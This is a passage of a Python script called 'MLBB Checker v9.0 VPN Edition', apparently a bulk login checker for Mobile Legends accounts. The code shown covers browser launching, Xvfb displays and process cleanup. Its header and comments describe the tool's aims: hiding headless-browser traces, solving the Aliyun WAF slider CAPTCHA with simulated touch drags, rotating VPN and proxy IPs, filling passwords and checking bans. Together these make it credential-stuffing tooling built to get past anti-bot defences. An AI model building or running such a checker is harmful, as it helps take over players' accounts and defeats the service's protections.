# -*- coding: utf-8 -*-
# ============================================================================
#  MLBB Checker v9.0 VPN Edition — Patchright / System Chromium
#
#  Cross-platform : Windows, Linux, Termux (Native Bionic Chromium & proot-distro)
#  Network mode   : VPN-First (gate/cooldown/IP rotation coordination via --vpn-cmd / --vpn-wait)
#  Slider solver  : CDP Touch Events (_human_drag + solve_waf)
# ============================================================================
import asyncio
import atexit
import argparse
import base64
import contextlib
import datetime
from collections import deque
import gc
import hashlib
import inspect
import ipaddress
import json
import math
import os
import platform
import random
import re
import secrets
import shutil
import signal
import socket
import ssl
import struct
import subprocess
import sys
import tempfile
import threading
import time
import unicodedata
import weakref
import zlib
# ponytail: unshadow stdlib http for urllib.request, then restore script dir so info.py imports
_script_dir = os.path.dirname(os.path.abspath(__file__))
_popped_cwd = False
if sys.path and os.path.abspath(sys.path[0]) == _script_dir:
    sys.path.pop(0)
    _popped_cwd = True
import urllib.error
import urllib.parse
import urllib.request
if _popped_cwd:
    sys.path.insert(0, _script_dir)

# Global emergency PID tracker to prevent zombie processes (Cross-platform: Windows/Linux/Termux)
_driver_pid = None
_driver_pids: set[int] = set()
_pw_instance = None
_pw_instances: list = []
_lookup_exec = None
_BG_TASKS: set[asyncio.Task] = set()
_INIT_RESOLVER_HOSTS: set[str] = set()
_BROWSER_MOUSE_LOCKS: "weakref.WeakKeyDictionary[object, asyncio.Lock]" = weakref.WeakKeyDictionary()
_WIN_FILL_LOCKS: "weakref.WeakKeyDictionary[object, asyncio.Lock]" = weakref.WeakKeyDictionary()

def _get_win_fill_lock() -> asyncio.Lock:
    """Serialize brief WinGUI form fills (not drags) so Chrome focus races never truncate passwords."""
    loop = asyncio.get_running_loop()
    lk = _WIN_FILL_LOCKS.get(loop)
    if lk is None:
        lk = asyncio.Lock()
        _WIN_FILL_LOCKS[loop] = lk
    return lk

def _track_bg_task(coro) -> asyncio.Task:
    t = asyncio.create_task(coro)
    _BG_TASKS.add(t)
    t.add_done_callback(_BG_TASKS.discard)
    return t
_BROWSER_META: "weakref.WeakKeyDictionary[object, tuple]" = weakref.WeakKeyDictionary()
_LAUNCHED_BROWSERS: "weakref.WeakSet[object]" = weakref.WeakSet()
_CDP_PROCS: dict[int, tuple] = {}
_CDP_XVFBS: dict[int, tuple] = {}
_CDP_XVFB_DISPS: dict[int, str] = {}
_LAUNCH_LOCK: asyncio.Lock | None = None
_ACTIVE_TABS = 1

def _get_browser_mouse_lock(browser) -> asyncio.Lock:
    if browser is None:
        return asyncio.Lock()
    lk = _BROWSER_MOUSE_LOCKS.get(browser)
    if lk is None:
        lk = asyncio.Lock()
        try:
            _BROWSER_MOUSE_LOCKS[browser] = lk
        except TypeError:
            pass
    return lk

def _calc_browser_count(workers: int, avail_mb: float = 0.0, no_swap: bool = False) -> int:
    """Compute safe multi-browser Chromium process count (~3 workers/browser; 2 browsers for w=2 on roomy RAM)."""
    w = max(1, int(workers))
    if w <= 1 or _PLAT.get('is_android') or _PLAT.get('is_termux_native'):
        return 1
    want = 2 if (w == 2 and avail_mb >= 2400) else max(1, (w + 2) // 3)
    if (not _PLAT.get('is_win')) and (not _PLAT.get('is_android')) and w <= 4 and (avail_mb <= 0 or avail_mb >= 700.0 + w * 420.0):
        want = w
    if avail_mb > 0:
        reserve = 700.0 if no_swap else 500.0
        extra_mb = max(0.0, avail_mb - reserve - w * 140.0)
        ram_cap = 1 + int(extra_mb / 280.0)
        want = min(want, max(1, ram_cap))
    return max(1, min(6, want, w))

def _detect_platform() -> dict:
    is_win = (os.name == 'nt')
    termux_env = bool(os.environ.get('TERMUX_VERSION')) or ('/com.termux/' in os.environ.get('PREFIX', ''))
    termux_fs = os.path.exists('/data/data/com.termux/files/usr')
    has_os_rel = os.path.exists('/etc/os-release')
    is_android = (not is_win) and (bool(os.environ.get('UFASPROXY_TERMUX_PROOT')) or ('ANDROID_ROOT' in os.environ) or termux_env or termux_fs)
    is_termux_native = (not is_win) and (termux_env or termux_fs) and (not has_os_rel)
    is_proot = (not is_win) and is_android and has_os_rel
    shm_ok = is_win or (os.path.isdir('/dev/shm') and os.access('/dev/shm', os.W_OK))
    tag = 'Windows' if is_win else ('Termux-Native' if is_termux_native else ('Termux-Proot' if is_proot else 'Linux'))
    return {
        'is_win': is_win,
        'is_android': is_android,
        'is_termux_native': is_termux_native,
        'is_proot': is_proot,
        'shm_ok': shm_ok,
        'arch': (platform.machine() or '').lower(),
        'tag': tag,
    }

_PLAT = _detect_platform()

def _has_wsl_d3d12_gpu() -> bool:
    """Detect WSLg D3D12 hardware GPU bridge when explicitly enabled (UFASPROXY_WSL_GPU=1)."""
    if _PLAT.get('is_win') or _PLAT.get('is_termux_native'):
        return False
    # Opt-in only: ANGLE D3D12 under Linux UA mismatches WebGL vendor and drops Aliyun slider pass (70% vs 88% SwiftShader).
    if os.environ.get('UFASPROXY_WSL_GPU') != '1':
        return False
    return os.path.exists('/dev/dxg') and os.path.exists('/usr/lib/dri/d3d12_dri.so')
_USING_STEALTH_PATCH = False
_USING_PATCHRIGHT = False
_USING_PATCHRIGHT_LINUX = False
_XVFB_PROC = None
_XVFB_PROCS: list = []
_XVFB_OWNED_DISPS: set[str] = set()
_LAST_XVFB: tuple | None = None
_CHROME_MAJOR_CACHE: dict[str, str] = {}

def _find_system_chromium() -> str | None:
    prefix_bin = os.path.join(os.environ.get('PREFIX', '/data/data/com.termux/files/usr'), 'bin')
    cands = [
        os.environ.get('CHROMIUM_PATH', ''),
        shutil.which('chromium') or '',
        shutil.which('chromium-browser') or '',
        shutil.which('google-chrome') or '',
    ]
    if _PLAT['is_win']:
        for root_env in ('LOCALAPPDATA', 'PROGRAMFILES', 'PROGRAMFILES(X86)'):
            base_p = os.environ.get(root_env, '')
            if base_p:
                cands.extend([
                    os.path.join(base_p, 'Google', 'Chrome', 'Application', 'chrome.exe'),
                    os.path.join(base_p, 'BraveSoftware', 'Brave-Browser', 'Application', 'brave.exe'),
                    os.path.join(base_p, 'Microsoft', 'Edge', 'Application', 'msedge.exe'),
                    os.path.join(base_p, 'Chromium', 'Application', 'chrome.exe'),
                ])
    else:
        cands.extend([
            os.path.join(prefix_bin, 'chromium'),
            os.path.join(prefix_bin, 'chromium-browser'),
            '/usr/bin/chromium',
            '/usr/bin/chromium-browser',
        ])
    for cand in cands:
        if cand and os.path.isfile(cand):
            if _PLAT['is_win'] or os.access(cand, os.X_OK):
                return cand
    return None

def _find_google_chrome() -> str | None:
    """Locate Google Chrome (or Linux/Proot system Chromium fallback) for Patchright CDP."""
    cands = [
        os.environ.get('UFASPROXY_CHROME_PATH', ''),
        shutil.which('google-chrome') or '',
        shutil.which('google-chrome-stable') or '',
    ]
    if _PLAT['is_win']:
        import glob as _glob
        for root_env in ('LOCALAPPDATA', 'PROGRAMFILES', 'PROGRAMFILES(X86)'):
            base_p = os.environ.get(root_env, '')
            if base_p:
                cands.append(os.path.join(base_p, 'Google', 'Chrome', 'Application', 'chrome.exe'))
        cands.extend([
            os.environ.get('UFASPROXY_CHROMIUM_PATH', ''),
            shutil.which('chrome') or '',
        ])
        for _rel, _which in (
            (('BraveSoftware', 'Brave-Browser', 'Application', 'brave.exe'), 'brave'),
            (('Microsoft', 'Edge', 'Application', 'msedge.exe'), 'msedge'),
            (('Chromium', 'Application', 'chrome.exe'), ''),
        ):
            for root_env in ('LOCALAPPDATA', 'PROGRAMFILES', 'PROGRAMFILES(X86)'):
                base_p = os.environ.get(root_env, '')
                if base_p:
                    cands.append(os.path.join(base_p, *_rel))
            if _which:
                cands.append(shutil.which(_which) or '')
        local_app = os.environ.get('LOCALAPPDATA', '')
        if local_app:
            ms_pw = os.path.join(local_app, 'ms-playwright')
            for _pat in ('chromium-*/chrome-win*/chrome.exe',):
                cands.extend(sorted(_glob.glob(os.path.join(ms_pw, _pat)), reverse=True))
    else:
        cands.extend(['/usr/bin/google-chrome', '/usr/bin/google-chrome-stable'])
        if not _PLAT['is_termux_native']:
            import glob as _glob
            cands.extend([
                os.environ.get('UFASPROXY_CHROMIUM_PATH', ''),
                shutil.which('chromium') or '',
                shutil.which('chromium-browser') or '',
                '/usr/bin/chromium',
                '/usr/bin/chromium-browser',
            ])
            for _ms_dir in (
                os.path.expanduser('~/.cache/ms-playwright'),
                '/root/.cache/ms-playwright',
            ):
                for _pat in ('chromium-*/chrome-linux*/chrome', 'chromium_headless_shell-*/chrome-linux*/chrome-headless-shell'):
                    cands.extend(sorted(_glob.glob(os.path.join(_ms_dir, _pat)), reverse=True))
    for cand in cands:
        if cand and os.path.isfile(cand) and (_PLAT['is_win'] or os.access(cand, os.X_OK)):
            return cand
    return None

def _detect_chrome_major(chrome_bin: str) -> str:
    """Return installed Chrome major version string for Windows UA alignment."""
    if chrome_bin in _CHROME_MAJOR_CACHE:
        return _CHROME_MAJOR_CACHE[chrome_bin]
    ver = '159'
    try:
        out = subprocess.check_output([chrome_bin, '--version'], text=True, stderr=subprocess.DEVNULL, timeout=4.0)
        m = re.search(r'(\d{2,3})\.\d+\.\d+\.\d+', out or '')
        if m:
            ver = m.group(1)
    except Exception:
        pass
    _CHROME_MAJOR_CACHE[chrome_bin] = ver
    return ver

def _ensure_xvfb_display(force_new: bool = False) -> str | None:
    """Start an invisible Xvfb display on Linux so Chrome runs headed without HeadlessChrome leaks."""
    global _XVFB_PROC, _LAST_XVFB
    _LAST_XVFB = None
    if os.name == 'nt' or _PLAT.get('is_termux_native'):
        return os.environ.get('DISPLAY')
    cur_disp = (os.environ.get('DISPLAY') or '').strip()
    if cur_disp.startswith(':') and cur_disp[1:].isdigit():
        if not os.path.exists(f'/tmp/.X11-unix/X{cur_disp[1:]}'):
            os.environ.pop('DISPLAY', None)
            cur_disp = ''
    _live_xvfbs = [p for p in _XVFB_PROCS if p is not None and p.poll() is None]
    if cur_disp and cur_disp in _XVFB_OWNED_DISPS and not _live_xvfbs:
        cur_disp = ''
    if cur_disp and not (force_new and (_live_xvfbs or _XVFB_PROCS)):
        return cur_disp
    xvfb_bin = shutil.which('Xvfb')
    if not xvfb_bin:
        return cur_disp or None
    for disp_num in range(90, 180):
        sock_p = f'/tmp/.X11-unix/X{disp_num}'
        lock_p = f'/tmp/.X{disp_num}-lock'
        if os.path.exists(sock_p) or os.path.exists(lock_p):
            continue
        try:
            proc = subprocess.Popen(
                [xvfb_bin, f':{disp_num}', '-screen', '0', '1280x720x24', '-nolisten', 'tcp'],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
            )
            for _ in range(25):
                if proc.poll() is not None:
                    break
                if os.path.exists(sock_p):
                    _XVFB_PROC = proc
                    _XVFB_PROCS.append(proc)
                    disp_str = f':{disp_num}'
                    _XVFB_OWNED_DISPS.add(disp_str)
                    _LAST_XVFB = (proc, disp_str)
                    if not cur_disp or cur_disp in _XVFB_OWNED_DISPS:
                        os.environ['DISPLAY'] = disp_str
                    return disp_str
                time.sleep(0.08)
            if proc.poll() is None:
                proc.terminate()
        except Exception:
            pass
    return cur_disp or None

def _acquire_instance_lock():
    """Prevent two VPN checker processes from running concurrently on the same machine."""
    import tempfile
    fh = None
    for lock_dir in (tempfile.gettempdir(), _script_dir):
        lock_path = os.path.join(lock_dir, "mlbb_old_vpn_checker.lock")
        try:
            fh = open(lock_path, "a+")
            break
        except OSError:
            fh = None
            continue
    if fh is None:
        raise RuntimeError("Unable to open checker lock file.")
    try:
        if os.name == 'nt':
            import msvcrt
            # Lock byte offset 1024 so offset 0 stays readable by another instance for PID reporting
            fh.seek(1024)
            msvcrt.locking(fh.fileno(), msvcrt.LK_NBLCK, 1)
        else:
            import fcntl
            fcntl.flock(fh.fileno(), fcntl.LOCK_EX | fcntl.LOCK_NB)
        fh.seek(0)
        fh.truncate()
        fh.write(f"{os.getpid():<16}")
        fh.flush()
        return fh
    except Exception as e:
        try:
            fh.seek(0)
            old_pid = fh.read(64).strip() or "?"
        except Exception:
            old_pid = "?"
        try:
            fh.close()
        except Exception:
            pass
        if isinstance(e, OSError) and getattr(e, 'errno', None) in (38, 95, 22):
            return None
        raise RuntimeError(f"Another old_browser_vpn.py instance is already active (PID {old_pid}). Stop it before starting a new one.")

def _release_instance_lock(fh):
    if not fh:
        return
    try:
        if os.name == 'nt':
            import msvcrt
            fh.seek(1024)
            msvcrt.locking(fh.fileno(), msvcrt.LK_UNLCK, 1)
        else:
            import fcntl
            fcntl.flock(fh.fileno(), fcntl.LOCK_UN)
    except Exception:
        pass
    try:
        fh.close()
    except Exception:
        pass

def _proc_descendants(root_pid: int) -> list[int]:
    """Pure-Python /proc descendant walk so cleanup works without pkill/procps and kills grandchildren."""
    children: dict[int, list[int]] = {}
    try:
        for ent in os.listdir('/proc'):
            if not ent.isdigit():
                continue
            try:
                with open(f'/proc/{ent}/stat', 'r', encoding='ascii', errors='ignore') as f:
                    raw = f.read()
                rp = raw.rfind(')')
                if rp != -1:
                    ppid = int(raw[rp + 2:].split()[1])
                    children.setdefault(ppid, []).append(int(ent))
            except Exception:
                pass
    except Exception:
        return []
    order, stack, seen = [], [root_pid], {root_pid}
    while stack:
        cur = stack.pop()
        for ch in children.get(cur, ()):
            if ch not in seen:
                seen.add(ch)
                order.append(ch)
                stack.append(ch)
    return list(reversed(order))

_ovpn_pid = None

def _kill_pid_tree(pid: int | None):
    if not pid:
        return
    try:
        if os.name == 'nt':
            subprocess.run(
                ["taskkill", "/F", "/T", "/PID", str(pid)],
                stdin=subprocess.DEVNULL,
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                creationflags=getattr(subprocess, 'CREATE_NO_WINDOW', 0),
                timeout=3.0,
            )
        else:
            descs = _proc_descendants(pid)
            try:
                pgid = os.getpgid(pid)
                if pgid != os.getpgrp():
                    os.killpg(pgid, signal.SIGKILL)
            except Exception:
                pass
            for ch in descs:
                try:
                    os.kill(ch, signal.SIGKILL)
                except Exception:
                    pass
            try:
                os.kill(pid, signal.SIGKILL)
            except Exception:
                pass
    except Exception:
        pass

def _stop_xvfb_entry(entry: tuple | None):
    """Terminate an owned Xvfb subprocess and release its display tracking."""
    global _XVFB_PROC
    if not entry:
        return
    xp, disp_str = entry
    if xp is not None:
        if xp.poll() is None:
            with contextlib.suppress(Exception):
                xp.terminate()
                xp.wait(timeout=1.5)
            if xp.poll() is None:
                with contextlib.suppress(Exception):
                    xp.kill()
        while xp in _XVFB_PROCS:
            _XVFB_PROCS.remove(xp)
        if _XVFB_PROC is xp:
            _XVFB_PROC = _XVFB_PROCS[-1] if _XVFB_PROCS else None
    if disp_str:
        _XVFB_OWNED_DISPS.discard(disp_str)
        if (os.environ.get('DISPLAY') or '').strip() == disp_str:
            os.environ.pop('DISPLAY', None)

def _terminate_cdp_proc_entry(entry: tuple | None):
    if not entry:
        return
    proc, ud_dir = entry
    if proc is not None and proc.poll() is None:
        with contextlib.suppress(Exception):
            proc.terminate()
            proc.wait(timeout=0.8)
        if proc.poll() is None:
            with contextlib.suppress(Exception):
                proc.kill()
    if ud_dir:
        shutil.rmtree(ud_dir, ignore_errors=True)

def _release_cdp_xvfb(pid: int | None) -> tuple | None:
    """Pop pid's Xvfb ownership; transfer it to a live sibling on the same display or return it to stop."""
    if not pid:
        return None
    _CDP_XVFB_DISPS.pop(pid, None)
    xv_entry = _CDP_XVFBS.pop(pid, None)
    if not xv_entry:
        return None
    disp_s = xv_entry[1] if len(xv_entry) > 1 else ''
    if disp_s:
        for sib_pid, sib_disp in _CDP_XVFB_DISPS.items():
            if sib_disp == disp_s:
                _CDP_XVFBS.setdefault(sib_pid, xv_entry)
                return None
    return xv_entry

def _cleanup_cdp_proc(pid: int | None):
    """Terminate a clean-Chrome CDP subprocess, its owned Xvfb display, and its temp profile directory."""
    if not pid:
        return
    entry = _CDP_PROCS.pop(pid, None)
    xv_entry = _release_cdp_xvfb(pid)
    _terminate_cdp_proc_entry(entry)
    _stop_xvfb_entry(xv_entry)

async def _run_daemon_blocking(fn, *args, timeout_s: float = 2.5):
    """Run blocking cleanup on a daemon thread so asyncio.run() never hangs on default executor shutdown."""
    loop = asyncio.get_running_loop()
    fut = loop.create_future()
    def _worker():
        try:
            res = fn(*args)
            if not loop.is_closed():
                loop.call_soon_threadsafe(lambda f=fut, r=res: f.done() or f.set_result(r))
        except BaseException as exc:
            if not loop.is_closed():
                loop.call_soon_threadsafe(lambda f=fut, e=exc: f.done() or f.set_exception(e))
    t = threading.Thread(target=_worker, daemon=True)
    t.start()
    return await asyncio.wait_for(fut, timeout=timeout_s)

async def _close_cdp_browser(b_obj) -> None:
    """Close a clean-Chrome CDP handle, its Chromium process tree, temp profile, and Playwright driver."""
    global _driver_pid, _pw_instance
    if b_obj is None:
        return
    meta_pid, meta_pw = _BROWSER_META.pop(b_obj, (None, None))
    # Send Browser.close so Chrome flushes Cache_Data/index cleanly before PID cleanup
    try:
        if hasattr(b_obj, 'new_browser_cdp_session'):
            cdp_bs = await asyncio.wait_for(b_obj.new_browser_cdp_session(), timeout=1.0)
            await asyncio.wait_for(cdp_bs.send("Browser.close"), timeout=1.0)
    except Exception:
        pass
    with contextlib.suppress(BaseException):
        await asyncio.wait_for(b_obj.close(), timeout=1.5)
    _clean_coros = []
    if meta_pid:
        entry = _CDP_PROCS.pop(meta_pid, None)
        xv_entry = _release_cdp_xvfb(meta_pid)
        def _proc_clean():
            _terminate_cdp_proc_entry(entry)
            _kill_pid_tree(meta_pid)
            _stop_xvfb_entry(xv_entry)
        _clean_coros.append(_run_daemon_blocking(_proc_clean, timeout_s=3.5))
        _driver_pids.discard(meta_pid)
        if _driver_pid == meta_pid:
            _driver_pid = None
    if meta_pw is not None:
        async def _stop_pw():
            with contextlib.suppress(BaseException):
                await asyncio.wait_for(meta_pw.stop(), timeout=1.5)
        _clean_coros.append(_stop_pw())
        if meta_pw in _pw_instances:
            _pw_instances.remove(meta_pw)
        if _pw_instance is meta_pw:
            _pw_instance = None
    if _clean_coros:
        with contextlib.suppress(BaseException):
            await asyncio.gather(*_clean_coros, return_exceptions=True)

def _is_cdp_non_incognito_browser(b_obj) -> bool:
    return bool(_USING_PATCHRIGHT and not _PLAT['is_termux_native'] and b_obj is not None and b_obj in _BROWSER_META and b_obj not in _LAUNCHED_BROWSERS)

def _will_use_cdp_chrome() -> bool:
    return bool(
        not _PLAT['is_termux_native']
        and _PATCHRIGHT_AVAILABLE
        and _pr_async_playwright is not None
        and _find_google_chrome()
    )

_HTTP_CACHE_SEED_DIR = os.path.join(tempfile.gettempdir(), 'obv_http_seed_v1')
_HTTP_CACHE_SEED_LOCK = threading.Lock()
_HTTP_CACHE_SEED_TTL_S = 1800.0
_CACHE_COPY_IGNORE = shutil.ignore_patterns('*.tmp', '*lock*', 'Lock', 'Cookies*', 'Session*')

def _seed_worker_cache_dir(target_dir: str, seed_dir: str | None = None) -> bool:
    """Clone shared static HTTP disk cache into an empty per-worker cache dir to skip cold bundle downloads."""
    src = seed_dir or _HTTP_CACHE_SEED_DIR
    if not target_dir or not src or not os.path.isdir(target_dir):
        return False
    try:
        if any(os.scandir(target_dir)):
            return False
    except OSError:
        return False
    with _HTTP_CACHE_SEED_LOCK:
        if not os.path.isdir(src):
            return False
        try:
            if not any(os.scandir(src)):
                return False
            shutil.copytree(src, target_dir, dirs_exist_ok=True, ignore=_CACHE_COPY_IGNORE)
            return True
        except Exception:
            return False

def _save_http_cache_seed(src_dir: str, seed_dir: str | None = None, ttl_s: float = _HTTP_CACHE_SEED_TTL_S) -> bool:
    """Atomically snapshot a closed worker's HTTP cache dir as the node-wide seed once per TTL."""
    dst = seed_dir or _HTTP_CACHE_SEED_DIR
    if not src_dir or not dst or not os.path.isdir(src_dir):
        return False
    try:
        if not any(os.scandir(src_dir)):
            return False
    except OSError:
        return False
    with _HTTP_CACHE_SEED_LOCK:
        try:
            if os.path.isdir(dst) and any(os.scandir(dst)):
                if (time.time() - os.path.getmtime(dst)) < ttl_s:
                    return False
            parent = os.path.dirname(dst)
            if parent:
                os.makedirs(parent, exist_ok=True)
            tmp_dst = f"{dst}.tmp.{os.getpid()}.{threading.get_ident()}"
            old_dst = f"{dst}.old.{os.getpid()}.{threading.get_ident()}"
            shutil.rmtree(tmp_dst, ignore_errors=True)
            shutil.rmtree(old_dst, ignore_errors=True)
            shutil.copytree(src_dir, tmp_dst, ignore=_CACHE_COPY_IGNORE)
            if not any(os.scandir(tmp_dst)):
                shutil.rmtree(tmp_dst, ignore_errors=True)
                return False
            if os.path.isdir(dst):
                os.replace(dst, old_dst)
            os.replace(tmp_dst, dst)
            shutil.rmtree(old_dst, ignore_errors=True)
            return True
        except Exception:
            return False


def _is_http_cache_seed_fresh(seed_dir: str | None = None, ttl_s: float = _HTTP_CACHE_SEED_TTL_S) -> bool:
    """Return True when the node-wide HTTP cache seed directory exists, is non-empty, and is within TTL."""
    src = seed_dir or _HTTP_CACHE_SEED_DIR
    if not src or not os.path.isdir(src):
        return False
    try:
        if not any(os.scandir(src)):
            return False
        return (time.time() - os.path.getmtime(src)) < float(ttl_s)
    except OSError:
        return False

async def _prewarm_http_cache_seed(px_conf: dict | None = None, timeout_s: float = 12.0) -> bool:
    """Pre-warm the shared HTTP disk cache seed once before multi-worker fanout so initial workers hit disk cache."""
    if _is_http_cache_seed_fresh():
        return True
    warm_dir = tempfile.mkdtemp(prefix=f"obv_seedwarm_{os.getpid()}_")
    warm_b = None
    bridge_ref = None
    try:
        px_srv = ''
        if PROXY_ENABLED and px_conf:
            px_srv, bridge_ref = await _open_cdp_proxy_bridge(px_conf)
        warm_b = await asyncio.wait_for(
            launch_browser_smart(headless=HEADLESS, humanize=True, proxy_server=px_srv, disk_cache_dir=warm_dir),
            timeout=timeout_s,
        )
        if warm_b and getattr(warm_b, 'contexts', None):
            w_ctx = warm_b.contexts[0]
            w_page = w_ctx.pages[0] if w_ctx.pages else await asyncio.wait_for(w_ctx.new_page(), timeout=6.0)
            await _apply_cdp_asset_blocks(w_page, w_ctx, block_beacons=bool(PROXY_ENABLED or px_conf))
            await w_page.goto(LOGIN_PAGE, wait_until="domcontentloaded", timeout=int(timeout_s * 1000))
            with contextlib.suppress(Exception):
                await w_page.wait_for_load_state("networkidle", timeout=3500)
        await _close_cdp_browser(warm_b)
        warm_b = None
        return await _run_daemon_blocking(_save_http_cache_seed, warm_dir, timeout_s=4.0)
    except Exception:
        return False
    finally:
        if warm_b is not None:
            with contextlib.suppress(BaseException):
                await _close_cdp_browser(warm_b)
        if bridge_ref is not None:
            with contextlib.suppress(Exception):
                _pb_obj, _pb_port, _pb_slot = bridge_ref
                _pb_obj.close_zero_auth_port(_pb_port, remove_slot_user=_pb_slot)
        shutil.rmtree(warm_dir, ignore_errors=True)

def _prune_stale_cache_dirs(max_age_s: float = 21600.0) -> int:
    """Delete orphaned obv_cache_* temp dirs older than max_age_s left by killed runs."""
    tmp_root = tempfile.gettempdir()
    cutoff = time.time() - max(60.0, float(max_age_s))
    removed = 0
    try:
        with os.scandir(tmp_root) as it:
            for ent in it:
                if ent.name.startswith("obv_cache_") and ent.is_dir(follow_symlinks=False):
                    try:
                        if ent.stat(follow_symlinks=False).st_mtime < cutoff:
                            shutil.rmtree(ent.path, ignore_errors=True)
                            removed += 1
                    except OSError:
                        pass
    except OSError:
        pass
    return removed

def _alloc_free_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(('127.0.0.1', 0))
        return int(s.getsockname()[1])

def _kill_driver_tree():
    """Terminate all tracked driver/browser PID trees without touching active OpenVPN."""
    global _driver_pid, _XVFB_PROC
    pids = set(_driver_pids) | set(_CDP_PROCS.keys())
    if _driver_pid:
        pids.add(_driver_pid)
    _driver_pid = None
    _driver_pids.clear()
    if os.name == 'nt' and pids:
        ud_dirs = []
        for pid in pids:
            entry = _CDP_PROCS.pop(pid, None)
            _CDP_XVFB_DISPS.pop(pid, None)
            xv_entry = _CDP_XVFBS.pop(pid, None)
            if entry:
                proc, ud_dir = entry
                if proc is not None and proc.poll() is None:
                    with contextlib.suppress(Exception):
                        proc.terminate()
                if ud_dir:
                    ud_dirs.append(ud_dir)
            _stop_xvfb_entry(xv_entry)
        tk_procs = []
        for pid in pids:
            if not pid:
                continue
            with contextlib.suppress(Exception):
                tk_procs.append(subprocess.Popen(
                    ["taskkill", "/F", "/T", "/PID", str(pid)],
                    stdin=subprocess.DEVNULL,
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL,
                    creationflags=getattr(subprocess, 'CREATE_NO_WINDOW', 0),
                ))
        dl_tk = time.monotonic() + 1.5
        for tp in tk_procs:
            rem = max(0.05, dl_tk - time.monotonic())
            with contextlib.suppress(Exception):
                tp.wait(timeout=rem)
            if tp.poll() is None:
                with contextlib.suppress(Exception):
                    tp.kill()
        for ud_dir in ud_dirs:
            shutil.rmtree(ud_dir, ignore_errors=True)
    else:
        for pid in pids:
            _cleanup_cdp_proc(pid)
            _kill_pid_tree(pid)
    xp_list = list(_XVFB_PROCS)
    _XVFB_PROCS.clear()
    if _XVFB_PROC is not None and _XVFB_PROC not in xp_list:
        xp_list.append(_XVFB_PROC)
    _XVFB_PROC = None
    for xp in xp_list:
        with contextlib.suppress(Exception):
            xp.terminate()
            xp.wait(timeout=2.0)
        if xp.poll() is None:
            with contextlib.suppress(Exception):
                xp.kill()
    if (os.environ.get('DISPLAY') or '').strip() in _XVFB_OWNED_DISPS:
        os.environ.pop('DISPLAY', None)
    _XVFB_OWNED_DISPS.clear()

def _kill_ovpn_tree():
    """Emergency-kill tracked OpenVPN PID tree on process exit."""
    global _ovpn_pid
    opid = _ovpn_pid
    _ovpn_pid = None
    _kill_pid_tree(opid)

def _emergency_cleanup():
    _kill_driver_tree()
    _kill_ovpn_tree()
    if '_VPNPOOL_CFG' in globals():
        sh = _VPNPOOL_CFG.get('sh', '')
        if sh and _VPNPOOL_CFG.get('started'):
            _VPNPOOL_CFG['started'] = False
            try:
                subprocess.run(['bash', sh, 'stop'], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=8)
            except Exception:
                pass
        api_lid = _VPNPOOL_CFG.pop('api_lease_id', '')
        _VPNPOOL_CFG['api_lease_id'] = ''
        if api_lid:
            api_url = _VPNPOOL_CFG.get('api_url', '')
            api_tok = _VPNPOOL_CFG.get('api_token', '')
            _VPNPOOL_CFG['api_token'] = ''
            if isinstance(_VPNPOOL_CFG.get('proxy_urls'), dict):
                _VPNPOOL_CFG['proxy_urls'].clear()
            if '_LEASED_PROXIES_MEM' in globals():
                _LEASED_PROXIES_MEM.clear()
            if api_url:
                _rel_body = {'lease_id': api_lid}
                _mp_em = globals().get('_METER_PROXY')
                _td_em = _attach_meter_traffic(_rel_body, _mp_em) if '_attach_meter_traffic' in globals() else None
                try:
                    _rc_em, _ = _gw_api_call_sync(api_url, api_tok, 'POST', '/release', _rel_body, timeout_s=4.0)
                    if _rc_em not in (200, 403, 404) and '_rollback_meter_traffic' in globals():
                        _rollback_meter_traffic(_td_em, _mp_em)
                except Exception:
                    if '_rollback_meter_traffic' in globals():
                        _rollback_meter_traffic(_td_em, _mp_em)

atexit.register(_emergency_cleanup)

_SIG_COUNT = 0
_ACTIVE_MAIN_LOOP: asyncio.AbstractEventLoop | None = None
_ACTIVE_MAIN_TASK: asyncio.Task | None = None
_IN_SYNC_PROMPT = False


def _cancel_main_loop_gracefully() -> bool:
    """Schedule async task cancellation on the running loop instead of tearing down mid-select."""
    if _IN_SYNC_PROMPT:
        return False
    loop = _ACTIVE_MAIN_LOOP
    task = _ACTIVE_MAIN_TASK
    if loop is not None and task is not None and not loop.is_closed() and not task.done():
        try:
            loop.call_soon_threadsafe(task.cancel)
            return True
        except RuntimeError:
            pass
    return False


def _signal_exit_handler(signum, _frame):
    global _SIG_COUNT
    _SIG_COUNT += 1
    if _SIG_COUNT == 1 and _cancel_main_loop_gracefully():
        return
    if not _IN_SYNC_PROMPT and _SIG_COUNT >= 2 and _SIG_COUNT < 4:
        return  # Ignore duplicate termination signals while finally: releases leases/Chromium
    raise SystemExit(128 + signum)

for _sig_name in ("SIGTERM", "SIGHUP", "SIGBREAK"):
    _sig = getattr(signal, _sig_name, None)
    if _sig is not None:
        try:
            signal.signal(_sig, _signal_exit_handler)
        except Exception:
            pass

_ORIG_ENC = (getattr(sys.stdout, 'encoding', None) or '').lower()
for _s in (sys.stdout, sys.stderr):
    try:
        if os.name == 'nt' or 'utf' in _ORIG_ENC:
            _s.reconfigure(encoding='utf-8', errors='backslashreplace')
        else:
            _s.reconfigure(errors='backslashreplace')
    except Exception:
        pass

# ── Dependencies ─────────────────────────────────────────────────────────────
_PATCHRIGHT_AVAILABLE = False
_pr_async_playwright = None
try:
    from patchright.async_api import async_playwright as _pr_async_playwright
    _PATCHRIGHT_AVAILABLE = True
except ImportError:
    pass

if (not _PATCHRIGHT_AVAILABLE) or _PLAT['is_termux_native']:
    try:
        from playwright.async_api import async_playwright as _pw_check  # noqa: F401
    except ImportError:
        if _PLAT['is_termux_native']:
            print("[!] Playwright is not installed in Termux. Run: pip install playwright (or use proot-distro ubuntu)")
        else:
            print("[!] patchright/playwright not installed: pip install patchright playwright")
        sys.exit(1)

try:
    from Crypto.Cipher import AES
except ImportError:
    print("[!] pycryptodome is not installed: pip install pycryptodome")
    sys.exit(1)

try:
    import colorama
    if hasattr(colorama, 'just_fix_windows_console'):
        colorama.just_fix_windows_console()
    else:
        colorama.init()
except Exception:
    pass

# ── Optional: info.py (Player profile lookup) ────────────────────────────────
INFO_OK = False
get_player_info = None
get_full_upas_info = None
_check_account_ban = None
DeviceManager = None
INFO_IMPORT_ERR = None

try:
    from info import get_player_info as _gpi, DeviceManager as _DM
    get_player_info = _gpi
    DeviceManager = _DM
    try:
